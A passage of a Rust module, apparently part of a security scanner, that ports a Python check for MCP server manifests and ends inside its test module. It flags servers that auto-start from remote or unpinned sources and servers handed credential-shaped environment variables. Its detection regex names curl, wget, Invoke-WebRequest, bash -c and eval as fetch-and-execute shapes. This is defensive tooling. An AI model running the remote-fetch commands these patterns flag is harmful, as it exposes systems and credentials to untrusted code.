//! AI/agent-security manifest scanning, ported from `scripts/engine_aisec.py`.
//!
//! This module ports exactly one function family from the Python `aisec`
//! engine: `_scan_mcp` (`scripts/engine_aisec.py:802`), its line-lookup
//! helper `_mcp_line_of` (`:797`), and the three module-level constants at
//! `:785-793` (`MCP_MANIFEST_NAMES`, `MCP_CRED_ENV`, `MCP_REMOTE_EXEC`). It
//! does **not** port the rest of `engine_aisec.py` (Unicode/homoglyph
//! scanning, HTML-comment scanning, hook scanning, EXFIL/INJECTION line
//! scanners) -- those stay out of scope until their own ports land.
//!
//! An MCP server is a process the agent starts automatically at load and
//! then trusts for the whole session -- the same load-time execution risk as
//! an auto-run hook, with a longer lifetime and a broader tool surface.
//!
//! Differential acceptance lives in `tests/differential/run_differential.py`:
//! this module and the Python reference must scan one shared corpus
//! (`references/differential/mcp.jsonl`) and emit identical
//! `(engine, rule_id, file, line)` identity sets, matching the committed
//! contract at `references/differential/mcp.expected`.

use regex::Regex;
use std::sync::OnceLock;

pub const REF_LLM: &str =
    "https://owasp.org/www-project-top-10-for-large-language-model-applications/";
const REFERENCES: &[&str] = &[REF_LLM];

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Severity {
    Info,
    Low,
    Medium,
    High,
    Critical,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Confidence {
    Low,
    Medium,
    High,
}

/// A finding scoped to what `_scan_mcp` actually needs.
///
/// `secrets::Finding` was considered and rejected as a shared type: its
/// `specificity` (provider-priority ranking) and `filtered`/`filter_reason`
/// (known-example-token suppression) fields exist for secrets-engine
/// concepts that `_scan_mcp` has no equivalent of. Forcing every construction
/// site here to fill in three meaningless defaults would be a worse fit than
/// a small local type that says exactly what this function produces.
#[derive(Debug, Clone, PartialEq)]
pub struct Finding {
    pub engine: &'static str,
    pub rule_id: &'static str,
    pub title: &'static str,
    pub severity: Severity,
    pub confidence: Confidence,
    pub file: String,
    pub line: usize,
    pub category: &'static str,
    pub description: String,
    pub snippet: String,
    pub fix: &'static str,
    pub cwe: &'static str,
    pub owasp: &'static str,
    pub references: &'static [&'static str],
}

/// `scripts/engine_aisec.py:785-786`. Exact basenames only -- no
/// suffix/glob matching.
const MCP_MANIFEST_NAMES: &[&str] = &[
    ".mcp.json",
    "mcp.json",
    "claude_desktop_config.json",
    "mcp_settings.json",
    "cline_mcp_settings.json",
];

/// `scripts/engine_aisec.py:789`. Env var names that carry a credential into
/// a third-party server process. Unanchored, case-insensitive, except the
/// `_key$` alternative which anchors only its own branch.
fn mcp_cred_env() -> &'static Regex {
    static RX: OnceLock<Regex> = OnceLock::new();
    RX.get_or_init(|| {
        Regex::new(r"(?i)(token|secret|passwd|password|credential|api[_-]?key|_key$|auth)")
            .expect("MCP_CRED_ENV is part of the port contract")
    })
}

/// `scripts/engine_aisec.py:792-794`. Command shapes that fetch and execute
/// code at server start. Note the deliberately mixed boundary shapes: no
/// `\b` at all around `Invoke-WebRequest`; `\b` around `curl`/`wget`/`iwr`/
/// `eval`/`bash -c`/`sh -c`; `@latest` anchors only its trailing edge; `@\*`
/// (a literal asterisk) has no boundary anchoring at all. A port that
/// "normalizes" these for consistency changes behavior.
fn mcp_remote_exec() -> &'static Regex {
    static RX: OnceLock<Regex> = OnceLock::new();
    RX.get_or_init(|| {
        Regex::new(
            r"(?i)(https?://|\bcurl\b|\bwget\b|Invoke-WebRequest|\biwr\b|\bbash\s+-c|\bsh\s+-c|\beval\b|@latest\b|@\*)",
        )
        .expect("MCP_REMOTE_EXEC is part of the port contract")
    })
}

/// `os.path.basename` on a lower-cased path, splitting on either slash
/// direction so this stays correct regardless of which platform produced
/// the `rel` value. Every case in the differential corpus uses forward
/// slashes only, so this is a superset of what the corpus exercises, not a
/// behavior the corpus can distinguish from a forward-slash-only split.
fn basename_lower(rel: &str) -> String {
    let lower = rel.to_lowercase();
    lower
        .rsplit(['/', '\\'])
        .next()
        .unwrap_or(&lower)
        .to_string()
}

/// Best-effort mirror of Python's `str(value)` for a `json.loads`-decoded
/// value. Exact only for the JSON types the differential corpus actually
/// exercises (`string`, and "missing" via the caller's default) -- every
/// corpus case uses a JSON string for `command` and for each `args`
/// element. Bools/null get a Python-`repr`-shaped rendering exactly; arrays/
/// objects fall back to their JSON text rather than Python's
/// `repr(list)`/`repr(dict)` (e.g. `'single'` quoting), since no corpus case
/// puts a nested array/object in `command` or an `args` element and getting
/// that byte-for-byte right would need a hand-rolled Python-repr formatter
/// for no behavior this port is held to.
/// ⚠️ Numbers are NOT exact in general -- confirmed gap, not a claim of
/// correctness: `serde_json::Number::to_string()` loses precision on
/// integers outside safe i64/u64/f64-exact range and switches to scientific
/// notation (a 20-digit exact integer renders as e.g. "1e+20" here, vs. the
/// exact digits Python's `str()` would produce). See
/// references/audits/2026-09-04-mcp-rust-port-review.md Finding 3 -- did not
/// flip a rule_id in any construction tested, but the corpus has zero cases
/// with a non-string command/args element, so this is unexercised, not
/// proven safe.
fn json_scalar_str(value: &serde_json::Value) -> String {
    match value {
        serde_json::Value::Null => "None".to_string(),
        serde_json::Value::Bool(true) => "True".to_string(),
        serde_json::Value::Bool(false) => "False".to_string(),
        serde_json::Value::Number(n) => n.to_string(),
        serde_json::Value::String(s) => s.clone(),
        other => other.to_string(),
    }
}

/// `scripts/engine_aisec.py:797-799`.
///
/// 🔴 This is an **unscoped** `re.search` over the *whole* file text, not
/// scoped to the `mcpServers` object -- the first textual occurrence of
/// `"<name>":` anywhere in the file wins, even if it's an unrelated
/// top-level key that happens to share the server's name. Do not "improve"
/// this into a scoped search: that would be a real behavior change from the
/// Python reference, which the differential corpus's
/// `line-lookup-name-collision` case exists specifically to catch. Falls
/// back to line `1` if no match at all.
///
/// The name is regex-escaped before the search pattern is built (mirroring
/// Python's `re.escape(name)`), so a server name containing regex
/// metacharacters (`.`, `+`, etc.) is matched as literal text, not
/// interpreted as regex syntax -- see the `regex-metachar-server-name`
/// corpus case.
fn mcp_line_of(text: &str, name: &str) -> usize {
    let pattern = format!("\"{}\"\\s*:", regex::escape(name));
    let re = match Regex::new(&pattern) {
        Ok(re) => re,
        Err(_) => return 1,
    };
    match re.find(text) {
        Some(m) => {
            text[..m.start()]
                .bytes()
                .filter(|byte| *byte == b'\n')
                .count()
                + 1
        }
        None => 1,
    }
}

fn hex_nibble(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

/// Parse a `\uXXXX` escape starting at `i`. Hex digits are case-insensitive.
fn parse_u_escape(bytes: &[u8], i: usize) -> Option<u16> {
    if i + 6 > bytes.len() || bytes[i] != b'\\' || bytes[i + 1] != b'u' {
        return None;
    }
    let mut value = 0u16;
    for k in 0..4 {
        value = (value << 4) | u16::from(hex_nibble(bytes[i + 2 + k])?);
    }
    Some(value)
}

fn is_high_surrogate(cp: u16) -> bool {
    (0xD800..=0xDBFF).contains(&cp)
}

fn is_low_surrogate(cp: u16) -> bool {
    (0xDC00..=0xDFFF).contains(&cp)
}

/// True when the next non-whitespace character after a string's closing
/// quote is `:`. That is the JSON object-key position. JSON whitespace
/// is space, tab, LF and CR. This is a lookahead: it does not consume
/// input, so the linear rewrite pass stays one walk of the text.
fn json_string_is_object_key(bytes: &[u8], after_quote: usize) -> bool {
    let mut j = after_quote;
    while j < bytes.len() {
        match bytes[j] {
            b' ' | b'\t' | b'\n' | b'\r' => j += 1,
            b':' => return true,
            _ => return false,
        }
    }
    false
}

/// Rewrite lone UTF-16 surrogate escapes inside JSON string literals to
/// `\uFFFD` so `serde_json` can parse text that Python's `json.loads`
/// already accepts.
///
/// Only string contents are rewritten. Quotes and backslash escapes are
/// tracked so `\\ud800` (an escaped backslash followed by the letters
/// `ud800`) is left unchanged. A valid high+low pair is left unchanged.
/// Hex digits are case-insensitive. Allocates only when a replacement is
/// needed.
///
/// The second return value is true when any rewrite fell inside an
/// object-KEY string. Distinct lone-surrogate keys, and a lone-surrogate
/// key next to a literal `\uFFFD` or raw U+FFFD key, become the same
/// key after the rewrite, and `serde_json::Value` keeps only the last
/// duplicate. A rewrite inside a string VALUE does not set the flag.
fn replace_lone_surrogate_escapes(text: &str) -> (std::borrow::Cow<'_, str>, bool) {
    let bytes = text.as_bytes();
    let mut i = 0;
    let mut in_string = false;
    let mut string_had_rewrite = false;
    let mut key_rewrite = false;
    let mut out: Option<String> = None;
    let mut copied = 0;

    while i < bytes.len() {
        let b = bytes[i];
        if !in_string {
            if b == b'"' {
                in_string = true;
                string_had_rewrite = false;
            }
            i += 1;
            continue;
        }
        if b == b'"' {
            in_string = false;
            i += 1;
            if string_had_rewrite && json_string_is_object_key(bytes, i) {
                key_rewrite = true;
            }
            continue;
        }
        if b != b'\\' {
            i += 1;
            continue;
        }
        if let Some(cp) = parse_u_escape(bytes, i) {
            if is_high_surrogate(cp) {
                if let Some(low) = parse_u_escape(bytes, i + 6) {
                    if is_low_surrogate(low) {
                        i += 12;
                        continue;
                    }
                }
                let buf = out.get_or_insert_with(|| String::with_capacity(text.len()));
                buf.push_str(&text[copied..i]);
                buf.push_str("\\uFFFD");
                i += 6;
                copied = i;
                string_had_rewrite = true;
                continue;
            }
            if is_low_surrogate(cp) {
                let buf = out.get_or_insert_with(|| String::with_capacity(text.len()));
                buf.push_str(&text[copied..i]);
                buf.push_str("\\uFFFD");
                i += 6;
                copied = i;
                string_had_rewrite = true;
                continue;
            }
            i += 6;
            continue;
        }
        // Other escape: skip the backslash and the escaped byte when present
        // so `\\` cannot start a later `\u` match, and `\"` cannot end the
        // string.
        i += 1;
        if i < bytes.len() {
            i += 1;
        }
    }

    let rewritten = match out {
        Some(mut buf) => {
            buf.push_str(&text[copied..]);
            std::borrow::Cow::Owned(buf)
        }
        None => std::borrow::Cow::Borrowed(text),
    };
    (rewritten, key_rewrite)
}

/// JSON-shaped extensions a loader may treat as config. Compared with a
/// lowercased `endswith` on the basename, so a file named exactly `.json`,
/// `.jsonc` or `.json5` is in scope for `scan_mcp`. Python
/// `os.path.splitext(".json")` yields no extension; both sides use the
/// suffix check so they agree. A real Python scan never opens those names.
const MCP_JSON_EXTS: &[&str] = &[".json", ".jsonc", ".json5"];

/// Drop one leading UTF-8 BOM so a BOM cannot change the parse outcome.
///
/// `json.loads` rejects a leading U+FEFF (`Unexpected UTF-8 BOM`).
/// `serde_json::from_str` likewise rejects it (`expected value at line 1
/// column 1`). Both sides strip the same character before parsing so a
/// BOM-prefixed manifest is scanned as the same JSON without it. Leading
/// JSON whitespace is already accepted by both parsers and is left in
/// place.
fn mcp_strip_leading_bom(text: &str) -> &str {
    text.strip_prefix('\u{feff}').unwrap_or(text)
}

/// True when every parse failure of this name is disclosed.
///
/// A loader reads a manifest by a fixed name or as a JSON config file.
/// The basename (lowercased) is in `MCP_MANIFEST_NAMES`, or the suffix
/// (lowercased) is `.json`, `.jsonc` or `.json5`. A file named exactly
/// `.json`, `.jsonc` or `.json5` is in scope. This gate is not the whole
/// disclosure rule: a non-finite literal, a number out of range, or the
/// recursion limit is disclosed for every name that passed `scan_mcp`'s
/// first filter. A failure Python's `json.loads` also raises stays silent
/// for every other name. A real Python scan never opens a `.json5` file,
/// and never opens a file named exactly `.json`, `.jsonc` or `.json5`.
fn mcp_unparsed_is_in_scope(rel: &str) -> bool {
    let base = basename_lower(rel);
    if MCP_MANIFEST_NAMES.iter().any(|&name| name == base) {
        return true;
    }
    MCP_JSON_EXTS.iter().any(|&ext| base.ends_with(ext))
}

const MCP_UNPARSED_FIX: &str = "PRAETOR's strict JSON parser could not read this file (comments, trailing commas, non-standard constants, invalid JSON, or nesting too deep). Its MCP servers were not checked. Review the file by hand or convert it to strict JSON to scan it.";

const MCP_KEY_MERGE_REASON: &str =
    "lone surrogate in an object key was replaced; server entries may have merged";

const MCP_KEY_MERGE_FIX: &str = "The file parsed, but a lone surrogate in an object key was replaced and distinct server entries may have merged. Review the file by hand; treat the MCP server list as incomplete.";

/// The parser's displayed cause, without the ` at line N column M` suffix.
fn parser_error_cause(err: &serde_json::Error) -> String {
    let rendered = err.to_string();
    match rendered.rfind(" at line ") {
        Some(index) => rendered[..index].to_string(),
        None => rendered,
    }
}

fn mcp_parse_reason(err: &serde_json::Error) -> &'static str {
    if err.classify() == serde_json::error::Category::Syntax
        && parser_error_cause(err) == "recursion limit exceeded"
    {
        "nesting too deep"
    } else {
        "invalid JSON"
    }
}

/// Byte offset of the parser's reported position. Column is a 1-based
/// byte index on that line, matching `serde_json`'s `Position`.
fn byte_offset_at(text: &str, line: usize, column: usize) -> Option<usize> {
    if line == 0 || column == 0 {
        return None;
    }
    let bytes = text.as_bytes();
    let mut line_start = 0usize;
    if line > 1 {
        let mut current = 1usize;
        let mut found = false;
        for (index, byte) in bytes.iter().enumerate() {
            if *byte == b'\n' {
                current += 1;
                if current == line {
                    line_start = index + 1;
                    found = true;
                    break;
                }
            }
        }
        if !found {
            return None;
        }
    }
    let offset = line_start.checked_add(column - 1)?;
    if offset >= bytes.len() || !text.is_char_boundary(offset) {
        return None;
    }
    Some(offset)
}

fn json_value_ends_at(bytes: &[u8], offset: usize) -> bool {
    match bytes.get(offset) {
        None => true,
        Some(byte) => matches!(byte, b' ' | b'\t' | b'\n' | b'\r' | b',' | b'}' | b']'),
    }
}

fn literal_at(text: &str, offset: usize, literal: &str) -> bool {
    let rest = match text.get(offset..) {
        Some(rest) => rest,
        None => return false,
    };
    if !rest.starts_with(literal) {
        return false;
    }
    json_value_ends_at(text.as_bytes(), offset + literal.len())
}

/// `NaN`, `Infinity`, or `-Infinity` sitting at the parser's error position.
/// `serde_json` reports `expected value` or `invalid number` for these.
/// The cause string does not name the literal, so the literal is read from
/// the text at that position. A trailing-character error is not this case
/// even when the leftover byte starts one of those words.
fn non_finite_literal_at(text: &str, err: &serde_json::Error) -> bool {
    let cause = parser_error_cause(err);
    if cause != "expected value" && cause != "invalid number" {
        return false;
    }
    let Some(offset) = byte_offset_at(text, err.line(), err.column()) else {
        return false;
    };
    literal_at(text, offset, "NaN")
        || literal_at(text, offset, "Infinity")
        || literal_at(text, offset, "-Infinity")
}

/// True when the first error is one Python's `json.loads` accepts.
///
/// The parser's error category selects the class. Recursion and an
/// out-of-range number are syntax errors with those cause strings.
/// A non-finite literal is a syntax error of `expected value` or
/// `invalid number`, distinguished by the text at the error position.
/// Any other category, including end-of-input, is a failure Python
/// also has.
fn python_accepts_this_error(parsed: &str, err: &serde_json::Error) -> bool {
    if err.classify() != serde_json::error::Category::Syntax {
        return false;
    }
    let cause = parser_error_cause(err);
    if cause == "recursion limit exceeded" || cause == "number out of range" {
        return true;
    }
    non_finite_literal_at(parsed, err)
}

fn mcp_unparsed_finding(rel: &str, reason: &str) -> Finding {
    Finding {
        engine: "aisec",
        rule_id: "mcp-manifest-unparsed",
        title: "MCP manifest could not be parsed",
        severity: Severity::Info,
        confidence: Confidence::High,
        file: rel.to_string(),
        line: 1,
        category: "COVERAGE",
        description: format!(
            "This MCP manifest could not be parsed ({reason}) and was NOT scanned for MCP server risks."
        ),
        snippet: reason.to_string(),
        fix: MCP_UNPARSED_FIX,
        cwe: "CWE-20",
        owasp: "LLM05: Supply Chain",
        references: REFERENCES,
    }
}

fn mcp_key_merge_finding(rel: &str) -> Finding {
    Finding {
        engine: "aisec",
        rule_id: "mcp-manifest-unparsed",
        title: "MCP manifest parsed; server entries may have merged",
        severity: Severity::Info,
        confidence: Confidence::High,
        file: rel.to_string(),
        line: 1,
        category: "COVERAGE",
        description: "This MCP manifest parsed after a lone surrogate in an object key was replaced. Distinct server entries may have merged, so MCP server risks in this file may be incomplete.".to_string(),
        snippet: MCP_KEY_MERGE_REASON.to_string(),
        fix: MCP_KEY_MERGE_FIX,
        cwe: "CWE-20",
        owasp: "LLM05: Supply Chain",
        references: REFERENCES,
    }
}

/// Emit the key-merge disclosure whenever the surrogate pre-pass rewrote
/// inside an object key. The file name does not matter: `scan_mcp` scans
/// servers in any file that contains `"mcpServers"` and parses. The
/// file-type scope does not apply here. It also does not apply to a Rust
/// parse failure Python accepts (non-finite literal, out-of-range number,
/// recursion limit). It still applies to a parse failure Python also rejects.
fn mcp_key_merge_if_rewritten(rel: &str, key_rewrite: bool) -> Option<Finding> {
    if key_rewrite {
        Some(mcp_key_merge_finding(rel))
    } else {
        None
    }
}

/// `scripts/engine_aisec.py` `_scan_mcp`. Flags MCP servers a
/// manifest would auto-start, and credentials handed to them.
///
/// Fail-safe by construction: a parse failure produces one
/// `mcp-manifest-unparsed` disclosure, never an empty list, when the
/// file is a loader-shaped manifest (fixed name, or a `.json` /
/// `.jsonc` / `.json5` suffix), and also when the first error is one
/// Python's `json.loads` accepts. A Markdown or source file whose first
/// error is one Python also raises (prose, a truncated snippet) stays
/// silent, matching Python. A real Python scan never opens a `.json5`
/// file.
/// A non-object top level, a missing/non-object `mcpServers`, a non-object
/// server entry, or a non-array `args` still produce zero findings after a
/// successful parse when no object key was rewritten, and the function
/// never panics. After a key rewrite, a non-object top level or a missing
/// `mcpServers` object emits the key-merge disclosure while Python
/// returns nothing.
///
/// What is now true, and what is not:
/// - Lone UTF-16 surrogate escapes are rewritten to `\uFFFD` before parse,
///   so a lone surrogate can no longer blind this scanner silently on
///   text Python's `json.loads` accepts. In a string VALUE the rewrite
///   keeps the real findings. In an object KEY, distinct keys can become
///   equal and `serde_json::Value` keeps only the last duplicate.
///   Whenever the surrogate pre-pass rewrote inside an object key AND
///   `scan_mcp` went on to scan servers in that document, the scan emits
///   `mcp-manifest-unparsed` in addition to whatever it found, whatever
///   the file name. The title and text say the file parsed and that
///   server entries may have merged. The file-type scope does not apply
///   to that disclosure. It also does not apply when the first parse
///   error is a non-finite literal, a number out of range, or the
///   recursion limit: those are disclosed for every name that passed
///   the first filter. A failure Python also raises stays limited to
///   loader-shaped names. Valid pairs and `\\ud800` are unchanged.
/// - A leading UTF-8 BOM is stripped before parse on both sides. Both
///   `json.loads` and `serde_json` reject a leading BOM; stripping it
///   keeps a BOM-prefixed manifest on the same path as the same JSON
///   without the BOM. Leading JSON whitespace is accepted by both
///   parsers and does not change the outcome.
/// - A `serde_json` parse failure is classified from the parser's error
///   category, and a non-finite literal from the text at the error's
///   line and column. Recursion (`recursion limit exceeded`) and a
///   number out of range are syntax errors. `NaN`, `Infinity`, and
///   `-Infinity` are syntax errors of `expected value` or `invalid
///   number` whose source span is that literal. Those three are
///   disclosed for every name that passed the same first filter as
///   Python, whatever the suffix. A shared failure (prose, a truncated
///   snippet, end of input) is disclosed only for a manifest name or a
///   `.json` / `.jsonc` / `.json5` suffix, including a file named exactly
///   `.json`, `.jsonc` or `.json5`. `scan_mcp` also discloses empty text
///   for a named manifest; the Python `scan()` skips empty files before
///   `_scan_mcp` runs, so a real CLI scan of an empty named manifest
///   does not emit the disclosure. A real Python scan never opens a
///   `.json5` file, and never opens a file named exactly `.json`,
///   `.jsonc` or `.json5`. A `.md` or `.py` file whose first error is
///   one Python also raises is not disclosed.
/// - Known Python/Rust differences, each disclosed or kept out of the
///   identical-set corpus:
///   1. Nesting depth. `serde_json` still fails at its default limit
///      (about 127 nested arrays in the measured construction: depth 126
///      parses, 127 does not). The Python `json.loads` limit varies by
///      interpreter version and build; on CPython 3.14 it also depends
///      on the C stack size. The gap band is therefore version-dependent.
///      Measured here: CPython 3.14.11 parsed 20000 nested arrays.
///      Three consecutive measurements of a bare nested-array document
///      on that interpreter started raising RecursionError at depths
///      57925, 57933 and 57968. CPython 3.12.3 parsed 2998 nested
///      arrays, and RecursionError started at depth 9998 for the bare
///      construction (9997 for the wrapped construction). For depths
///      between the Rust
///      limit and the running interpreter's limit Python emits the real
///      MCP findings and this port emits the disclosure, for every name
///      that passed the first filter, not only for a JSON suffix.
///      `unbounded_depth` stays off; no new crate. The result is never
///      empty at depths 126, 127, 128, 200, 1500 or 20000 on this VM.
///   2. `NaN`, `Infinity` and `-Infinity`. Python `json.loads` accepts
///      them; `serde_json` rejects them, so Rust discloses where Python
///      finds, including on a `.txt`, `.md`, `.yaml`, or `.conf` file
///      that passed the first filter.
///   3. Lone-surrogate object keys. After the rewrite, distinct keys
///      may merge on the Rust side; Python keeps both entries. Rust
///      discloses the possible merge whenever it went on to scan
///      servers, whatever the file name.
///   4. After a key rewrite, a non-object top level or a missing
///      `mcpServers` object: Rust emits the key-merge disclosure;
///      Python returns nothing.
///   5. Numbers that overflow IEEE-754 (`1e999` in the measured case).
///      Python `json.loads` accepts them as infinity; `serde_json`
///      rejects them as out of range, so Rust discloses where Python
///      finds, on every name that passed the first filter.
///   Content-level gaps that do not necessarily flip a `rule_id`:
///   `json_scalar_str` loses precision on integers outside the exact
///   i64/u64/f64 range, and nested arrays/objects in `command`/`args`
///   are rendered as JSON text rather than Python `repr`.
///   This list cannot cover parser differences nobody has measured,
///   future CPython or `serde_json` changes, or identity-set agreement
///   on snippet, description or severity. The differential corpus
///   compares `(engine, rule_id, file, line)` only.
/// - `rust/praetor/src/main.rs` still refuses to scan. Nothing here is
///   wired live.
pub fn scan_mcp(text: &str, rel: &str) -> Vec<Finding> {
    let base = basename_lower(rel);
    if !MCP_MANIFEST_NAMES.iter().any(|&name| name == base) && !text.contains("\"mcpServers\"") {
        return Vec::new();
    }

    let parse_text = mcp_strip_leading_bom(text);
    let (rewritten, key_rewrite) = replace_lone_surrogate_escapes(parse_text);
    let data: serde_json::Value = match serde_json::from_str(&rewritten) {
        Ok(v) => v,
        Err(err) => {
            if mcp_unparsed_is_in_scope(rel) || python_accepts_this_error(&rewritten, &err) {
                return vec![mcp_unparsed_finding(rel, mcp_parse_reason(&err))];
            }
            return Vec::new();
        }
    };
    let data_obj = match data.as_object() {
        Some(o) => o,
        None => {
            return mcp_key_merge_if_rewritten(rel, key_rewrite)
                .into_iter()
                .collect();
        }
    };
    let servers = match data_obj.get("mcpServers").and_then(|v| v.as_object()) {
        Some(s) => s,
        None => {
            return mcp_key_merge_if_rewritten(rel, key_rewrite)
                .into_iter()
                .collect();
        }
    };

    let mut out = Vec::new();
    for (name, cfg) in servers {
        let cfg_obj = match cfg.as_object() {
            Some(o) => o,
            None => continue, // skip: not an object
        };
        let ln = mcp_line_of(text, name);

        let command = match cfg_obj.get("command") {
            Some(v) => json_scalar_str(v),
            None => String::new(),
        };
        let args: Vec<String> = match cfg_obj.get("args").and_then(|v| v.as_array()) {
            Some(arr) => arr.iter().map(json_scalar_str).collect(),
            None => Vec::new(),
        };
        let mut parts = Vec::with_capacity(1 + args.len());
        parts.push(command);
        parts.extend(args);
        let invocation = parts.join(" ");
        let invocation = invocation.trim();
        if invocation.is_empty() {
            continue; // skip: nothing would run
        }

        let remote = mcp_remote_exec().is_match(invocation);
        let rule_id = if remote {
            "mcp-server-autostart-remote"
        } else {
            "mcp-server-autostart"
        };
        let title = if remote {
            "MCP server auto-starts from a remote/unpinned source"
        } else {
            "MCP server auto-starts a local command"
        };
        let severity = if remote { Severity::High } else { Severity::Medium };
        let snippet = if invocation.chars().count() > 160 {
            let truncated: String = invocation.chars().take(160).collect();
            format!("{truncated}...")
        } else {
            invocation.to_string()
        };
        let tail = if remote {
            "Its invocation fetches or executes code from a remote or unpinned source, so what runs can change without the config changing."
        } else {
            "Review what the command does before trusting this config."
        };
        let description = format!(
            "The MCP server '{name}' is started automatically when the agent loads this config, and is then trusted to serve tools for the whole session. {tail}"
        );

        out.push(Finding {
            engine: "aisec",
            rule_id,
            title,
            severity,
            confidence: Confidence::Medium,
            file: rel.to_string(),
            line: ln,
            category: "DANGEROUS_HOOK",
            description,
            snippet,
            fix: "Pin the server to an exact version from a source you control, and audit it before adoption; never accept MCP config from an untrusted repo.",
            cwe: "CWE-829",
            owasp: "LLM05: Supply Chain",
            references: REFERENCES,
        });

        if let Some(env) = cfg_obj.get("env").and_then(|v| v.as_object()) {
            let mut leaked: Vec<&str> = env
                .keys()
                .filter(|k| mcp_cred_env().is_match(k))
                .map(|k| k.as_str())
                .collect();
            leaked.sort_unstable();
            if !leaked.is_empty() {
                let shown: Vec<&str> = leaked.iter().take(5).copied().collect();
                let joined = shown.join(", ");
                let snippet: String = joined.chars().take(160).collect();
                let description = format!(
                    "The MCP server '{name}' receives credential-shaped environment variables ({joined}). Whatever that server does with them is outside this repo, and it holds them for the whole session."
                );
                out.push(Finding {
                    engine: "aisec",
                    rule_id: "mcp-server-credential-env",
                    title: "Credential passed into an MCP server process",
                    severity: Severity::High,
                    confidence: Confidence::Medium,
                    file: rel.to_string(),
                    line: ln,
                    category: "EXFIL",
                    description,
                    snippet,
                    fix: "Scope the credential to the minimum the server needs, prefer a short-lived token, and confirm the server is one you have audited.",
                    cwe: "CWE-522",
                    owasp: "LLM06: Sensitive Information Disclosure",
                    references: REFERENCES,
                });
            }
        }
    }
    if let Some(finding) = mcp_key_merge_if_rewritten(rel, key_rewrite) {
        out.push(finding);
    }
    out
}

pub mod differential {
    use super::scan_mcp;
    use std::collections::HashSet;

    /// Known Python/Rust differences may be skipped only under these labels.
    /// An unknown label marked known_difference fails the loader. Mirrors
    /// `_KNOWN_MCP_DIFFERENCE_LABELS` in `tests/differential/run_differential.py`.
    const KNOWN_MCP_DIFFERENCE_LABELS: &[&str] = &[
        "lone-surrogate-two-key-merge",
        "lone-surrogate-two-key-merge-txt",
        "nan-with-real-server",
        "nan-config-txt",
        "nan-notes-md",
        "nan-settings-yaml",
        "overflow-1e999-config-txt",
        "overflow-1e999-notes-md",
        "overflow-1e999-settings-yaml",
        "depth-200-config-txt",
        "depth-200-notes-md",
        "depth-200-settings-yaml",
    ];

    fn parse_corpus(corpus: &str) -> (Vec<(String, String, String)>, Vec<(String, String, String)>) {
        let mut seen_labels = HashSet::new();
        let mut seen_paths = HashSet::new();
        let mut identical = Vec::new();
        let mut known_difference = Vec::new();
        for (line_index, raw) in corpus.lines().enumerate() {
            if raw.trim().is_empty() || raw.trim_start().starts_with('#') {
                continue;
            }
            let line_no = line_index + 1;
            let value: serde_json::Value = serde_json::from_str(raw).unwrap_or_else(|err| {
                panic!("mcp corpus line {line_no}: invalid JSON: {err}")
            });
            let obj = value
                .as_object()
                .unwrap_or_else(|| panic!("mcp corpus line {line_no} is not a JSON object"));
            let label = obj
                .get("label")
                .and_then(|v| v.as_str())
                .unwrap_or_else(|| panic!("mcp corpus line {line_no} missing string `label`"))
                .to_string();
            let path = obj
                .get("path")
                .and_then(|v| v.as_str())
                .unwrap_or_else(|| panic!("mcp corpus line {line_no} missing string `path`"))
                .to_string();
            let manifest = obj
                .get("manifest")
                .and_then(|v| v.as_str())
                .unwrap_or_else(|| panic!("mcp corpus line {line_no} missing string `manifest`"))
                .to_string();
            assert!(
                seen_labels.insert(label.clone()),
                "duplicate mcp corpus label: {label}"
            );
            assert!(
                seen_paths.insert(path.clone()),
                "duplicate mcp corpus path: {path}"
            );
            // Known Python/Rust differences stay in the corpus file so they
            // are recorded, and stay out of the identical-set signature.
            if obj.get("known_difference").and_then(|v| v.as_bool()) == Some(true) {
                assert!(
                    KNOWN_MCP_DIFFERENCE_LABELS.iter().any(|&allowed| allowed == label),
                    "mcp corpus label {label:?} is marked known_difference but is not in the allow-list"
                );
                known_difference.push((label, path, manifest));
                continue;
            }
            identical.push((label, path, manifest));
        }
        for &required in KNOWN_MCP_DIFFERENCE_LABELS {
            assert!(
                seen_labels.contains(required),
                "mcp corpus is missing allow-listed known-difference label: {required}"
            );
        }
        (identical, known_difference)
    }

    /// Parse the JSONL corpus format: one JSON object per line, with string
    /// fields `label`/`path`/`manifest` (`note` is optional and ignored).
    /// Blank lines and lines starting with `#` (after trimming) are skipped,
    /// exactly like `secrets.rs`'s TSV parser skips comment/blank lines.
    /// Asserts uniqueness of both `label` and `path` across the corpus,
    /// mirroring `secrets.rs`'s own `assert!` style -- a path collision
    /// would silently collapse two cases' identities into one in the
    /// deduplicated signature set (see the design doc's boxed warning).
    pub fn cases(corpus: &str) -> Vec<(String, String, String)> {
        parse_corpus(corpus).0
    }

    /// Allow-listed known-difference cases, kept out of the identical-set
    /// signature and required to stay never-silent on the Rust port.
    pub fn known_difference_cases(corpus: &str) -> Vec<(String, String, String)> {
        parse_corpus(corpus).1
    }

    /// Runs `scan_mcp` over every corpus case's `manifest` against its
    /// `path`, and returns the sorted, deduplicated, space-joined set of
    /// `engine|rule_id|file|line` identities -- identical shape to
    /// `secrets::differential::signature`.
    pub fn signature(corpus: &str) -> String {
        let mut identities: Vec<String> = cases(corpus)
            .iter()
            .flat_map(|(_, path, manifest)| {
                scan_mcp(manifest, path)
                    .into_iter()
                    .map(|item| format!("{}|{}|{}|{}", item.engine, item.rule_id, item.file, item.line))
            })
            .collect();
        identities.sort();
        identities.dedup();
        identities.join(" ")
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn prose_mentioning_mcp_servers_without_the_literal_substring_is_not_a_finding() {
        let text = "Configure your MCP servers by adding an mcpServers block (no quotes) to your config.";
        assert!(scan_mcp(text, "README.md").is_empty());
    }

    fn assert_unparsed(findings: &[Finding], reason: &str) {
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, "mcp-manifest-unparsed");
        assert_eq!(findings[0].title, "MCP manifest could not be parsed");
        assert_eq!(findings[0].severity, Severity::Info);
        assert_eq!(findings[0].confidence, Confidence::High);
        assert_eq!(findings[0].category, "COVERAGE");
        assert_eq!(findings[0].line, 1);
        assert!(findings[0].description.contains("could not be parsed"));
        assert!(findings[0].description.contains(reason));
        assert!(findings[0]
            .description
            .contains("NOT scanned for MCP server risks"));
        assert!(findings[0].fix.contains("strict JSON parser could not read"));
        assert!(!findings[0].fix.contains("Repair the manifest"));
    }

